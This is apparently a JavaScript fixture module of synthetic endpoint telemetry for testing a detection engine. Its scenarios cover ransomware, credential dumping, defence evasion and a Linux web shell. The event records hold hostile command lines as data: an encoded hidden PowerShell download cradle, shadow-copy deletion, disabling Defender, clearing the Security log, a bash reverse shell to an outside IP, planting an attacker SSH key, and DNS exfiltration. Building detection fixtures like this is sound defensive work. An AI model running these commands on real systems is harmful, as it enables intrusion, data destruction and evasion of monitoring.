/**
 * Realistic telemetry scenarios.
 *
 * Each scenario is a causally-linked chain of events (a "kill chain" slice)
 * that a real endpoint would emit. They double as:
 *   - demo data for the console,
 *   - an end-to-end fixture proving the detection engine fires on real shapes,
 *   - a regression corpus for rules.
 *
 * Scenarios are deterministic given a seed so tests are stable.
 */
import { createHash } from 'node:crypto';

export const sha = (s) => createHash('sha256').update(s).digest('hex');

const t = (base, offsetSeconds) => new Date(base.getTime() + offsetSeconds * 1000).toISOString();

/** A Windows host compromised via a phishing document. */
export function phishingToRansomware(base = new Date('2026-11-28T09:00:00Z'), { hostname = 'FIN-WS-014' } = {}) {
  const correlation = 'corr-9f3a-phish';
  return [
    {
      event_type: 'network.connect', severity: 'info', occurred_at: t(base, 0), event_uid: `${hostname}-1`, correlation_id: correlation,
      host: { hostname, platform: 'windows', os: 'Windows 11 23H2' },
      process: { name: 'outlook.exe', image: 'C:\\Program Files\\Microsoft Office\\root\\Office16\\OUTLOOK.EXE', pid: 4102 },
      network: { direction: 'outbound', destination: { ip: '185.220.101.12', host: 'invoice-portal-secure.top', port: 443 }, protocol: 'tcp', bytes_out: 2140 },
      dns: { query: 'invoice-portal-secure.top', query_type: 'A', domain_age_days: 4 },
    },
    {
      event_type: 'file.create', severity: 'medium', occurred_at: t(base, 42), event_uid: `${hostname}-2`, correlation_id: correlation,
      host: { hostname, platform: 'windows' },
      file: { path: 'C:\\Users\\s.aili\\AppData\\Local\\Temp\\INV_2026_8891.docm', extension: '.docm', size: 184320, sha256: sha('dropper-docm'), direction: 'create' },
      process: { name: 'outlook.exe', pid: 4102 },
    },
    {
      event_type: 'process.start', severity: 'high', occurred_at: t(base, 74), event_uid: `${hostname}-3`, correlation_id: correlation,
      host: { hostname, platform: 'windows' },
      process: {
        name: 'powershell.exe', image: 'C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe', pid: 8812,
        command_line: 'powershell.exe -nop -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcA',
        parent: { name: 'winword.exe', image: 'C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE', pid: 7710 },
      },
      user: { name: 's.aili', domain: 'CORP' },
    },
    {
      event_type: 'network.connect', severity: 'medium', occurred_at: t(base, 96), event_uid: `${hostname}-4`, correlation_id: correlation,
      host: { hostname, platform: 'windows' },
      process: { name: 'powershell.exe', pid: 8812 },
      network: { direction: 'outbound', destination: { ip: '45.155.205.233', host: 'cdn-update-sync.xyz', port: 8443 }, protocol: 'tcp', bytes_in: 481204, bytes_out: 8120 },
    },
    {
      event_type: 'registry.set', severity: 'high', occurred_at: t(base, 131), event_uid: `${hostname}-5`, correlation_id: correlation,
      host: { hostname, platform: 'windows' },
      registry: { key: 'HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run', value: 'WindowsSync', value_data: 'C:\\Users\\s.aili\\AppData\\Roaming\\upd\\svc.exe' },
      process: { name: 'svc.exe', image: 'C:\\Users\\s.aili\\AppData\\Roaming\\upd\\svc.exe', pid: 9122 },
    },
    {
      event_type: 'process.start', severity: 'high', occurred_at: t(base, 240), event_uid: `${hostname}-6`, correlation_id: correlation,
      host: { hostname, platform: 'windows' },
      process: { name: 'vssadmin.exe', image: 'C:\\Windows\\System32\\vssadmin.exe', pid: 9911, command_line: 'vssadmin.exe delete shadows /all /quiet', parent: { name: 'svc.exe', pid: 9122 } },
    },
    {
      event_type: 'file.modify', severity: 'critical', occurred_at: t(base, 300), event_uid: `${hostname}-7`, correlation_id: correlation,
      host: { hostname, platform: 'windows' },
      file: { path: 'D:\\Finance\\2026\\Q4_ledger.xlsx.locked', extension: '.locked', entropy: 7.94, size_delta: 2048, direction: 'write' },
      process: { name: 'svc.exe', pid: 9122 },
    },
    ...Array.from({ length: 6 }, (_, i) => ({
      event_type: 'file.modify', severity: 'critical', occurred_at: t(base, 301 + i), event_uid: `${hostname}-8-${i}`, correlation_id: correlation,
      host: { hostname, platform: 'windows' },
      file: { path: `D:\\Finance\\2026\\doc_${i}.xlsx.locked`, extension: '.locked', entropy: 7.9 + i * 0.01, size_delta: 2048, direction: 'write' },
      process: { name: 'svc.exe', pid: 9122 },
    })),
  ];
}

/** Credential dumping on a server, then lateral RDP fan-out. */
export function credentialTheft(base = new Date('2026-11-29T02:10:00Z'), { hostname = 'APP-SRV-03' } = {}) {
  return [
    {
      event_type: 'process.access', severity: 'critical', occurred_at: t(base, 0), event_uid: `${hostname}-c1`,
      host: { hostname, platform: 'windows' },
      process: { name: 'procdump64.exe', image: 'C:\\Users\\Public\\procdump64.exe', pid: 6612, target: { name: 'lsass.exe' }, granted_access: '0x1410' },
      user: { name: 'Administrator' },
    },
    {
      event_type: 'file.create', severity: 'high', occurred_at: t(base, 18), event_uid: `${hostname}-c2`,
      host: { hostname, platform: 'windows' },
      file: { path: 'C:\\Users\\Public\\lsass_20261129.dmp', extension: '.dmp', size: 48120320, sha256: sha('lsass-dump'), direction: 'create' },
      process: { name: 'procdump64.exe', pid: 6612 },
    },
    {
      event_type: 'network.connect', severity: 'high', occurred_at: t(base, 140), event_uid: `${hostname}-c3`,
      host: { hostname, platform: 'windows' },
      network: { direction: 'outbound', destination: { ip: '10.20.4.31', port: 3389 }, protocol: 'tcp' },
      process: { name: 'mstsc.exe', pid: 7701 },
    },
    {
      event_type: 'network.connect', severity: 'high', occurred_at: t(base, 150), event_uid: `${hostname}-c4`,
      host: { hostname, platform: 'windows' },
      network: { direction: 'outbound', destination: { ip: '10.20.4.32', port: 3389 }, protocol: 'tcp' },
      process: { name: 'mstsc.exe', pid: 7701 },
    },
    {
      event_type: 'network.connect', severity: 'high', occurred_at: t(base, 160), event_uid: `${hostname}-c5`,
      host: { hostname, platform: 'windows' },
      network: { direction: 'outbound', destination: { ip: '10.20.4.33', port: 3389 }, protocol: 'tcp' },
      process: { name: 'mstsc.exe', pid: 7701 },
    },
    {
      event_type: 'network.connect', severity: 'high', occurred_at: t(base, 170), event_uid: `${hostname}-c6`,
      host: { hostname, platform: 'windows' },
      network: { direction: 'outbound', destination: { ip: '10.20.4.34', port: 3389 }, protocol: 'tcp' },
      process: { name: 'mstsc.exe', pid: 7701 },
    },
    {
      event_type: 'network.connect', severity: 'high', occurred_at: t(base, 180), event_uid: `${hostname}-c7`,
      host: { hostname, platform: 'windows' },
      network: { direction: 'outbound', destination: { ip: '10.20.4.35', port: 3389 }, protocol: 'tcp' },
      process: { name: 'mstsc.exe', pid: 7701 },
    },
  ];
}

/** Defence evasion: Defender disabled and exclusions added. */
export function defenseEvasion(base = new Date('2026-11-30T14:00:00Z'), { hostname = 'HR-LT-022' } = {}) {
  return [
    {
      event_type: 'process.start', severity: 'critical', occurred_at: t(base, 0), event_uid: `${hostname}-d1`,
      host: { hostname, platform: 'windows' },
      process: { name: 'powershell.exe', pid: 5120, command_line: 'powershell -command Set-MpPreference -DisableRealtimeMonitoring $true -ExclusionPath C:\\Users\\Public' },
    },
    {
      event_type: 'registry.set', severity: 'high', occurred_at: t(base, 12), event_uid: `${hostname}-d2`,
      host: { hostname, platform: 'windows' },
      registry: { key: 'HKLM\\SOFTWARE\\Policies\\Microsoft\\Windows Defender', value: 'DisableAntiSpyware', value_data: '1' },
    },
    {
      event_type: 'process.start', severity: 'high', occurred_at: t(base, 60), event_uid: `${hostname}-d3`,
      host: { hostname, platform: 'windows' },
      process: { name: 'wevtutil.exe', pid: 6101, command_line: 'wevtutil cl Security' },
    },
  ];
}

/** A Linux web server with a reverse shell and SSH key persistence. */
export function linuxWebShell(base = new Date('2026-12-01T03:22:00Z'), { hostname = 'web-01' } = {}) {
  return [
    {
      event_type: 'process.start', severity: 'critical', occurred_at: t(base, 0), event_uid: `${hostname}-l1`,
      host: { hostname, platform: 'linux', os: 'Ubuntu 24.04' },
      process: { name: 'bash', pid: 3321, command_line: 'bash -i >& /dev/tcp/91.240.118.42/4444 0>&1', parent: { name: 'php-fpm', pid: 2210 } },
    },
    {
      event_type: 'file.modify', severity: 'high', occurred_at: t(base, 95), event_uid: `${hostname}-l2`,
      host: { hostname, platform: 'linux' },
      file: { path: '/home/www-data/.ssh/authorized_keys', extension: '', direction: 'append', content_snippet: 'ssh-rsa AAAAB3NzaC1yc2E... kali@attacker' },
      process: { name: 'bash', pid: 3321 },
    },
    ...Array.from({ length: 32 }, (_, i) => ({
      event_type: 'dns.query', severity: 'high', occurred_at: t(base, 120 + i), event_uid: `${hostname}-l3-${i}`,
      host: { hostname, platform: 'linux' },
      dns: { query: `${('a9f3c2d1e8b7' + i.toString(16).padStart(4, '0')).repeat(3)}.exfil.duckdns.org`, query_type: 'TXT' },
      process: { name: 'dig', pid: 4401 },
    })),
  ];
}

/** Benign noise (should produce no detections). */
export function benignActivity(base = new Date('2026-12-02T10:00:00Z'), { hostname = 'DEV-WS-07' } = {}) {
  return [
    {
      event_type: 'process.start', severity: 'info', occurred_at: t(base, 0), event_uid: `${hostname}-b1`,
      host: { hostname, platform: 'windows' },
      process: { name: 'chrome.exe', image: 'C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe', command_line: '"C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe" --profile-directory=Default', signature: { status: 'valid', signer: 'Google LLC' } },
    },
    {
      event_type: 'dns.query', severity: 'info', occurred_at: t(base, 5), event_uid: `${hostname}-b2`,
      host: { hostname, platform: 'windows' },
      dns: { query: 'github.com', query_type: 'A', domain_age_days: 6100 },
    },
    {
      event_type: 'file.create', severity: 'info', occurred_at: t(base, 30), event_uid: `${hostname}-b3`,
      host: { hostname, platform: 'windows' },
      file: { path: 'C:\\Users\\dev\\Documents\\report.docx', extension: '.docx', size: 48210, direction: 'create' },
      process: { name: 'winword.exe' },
    },
  ];
}

export const SCENARIOS = {
  'phishing-to-ransomware': phishingToRansomware,
  'credential-theft': credentialTheft,
  'defense-evasion': defenseEvasion,
  'linux-webshell': linuxWebShell,
  'benign': benignActivity,
};
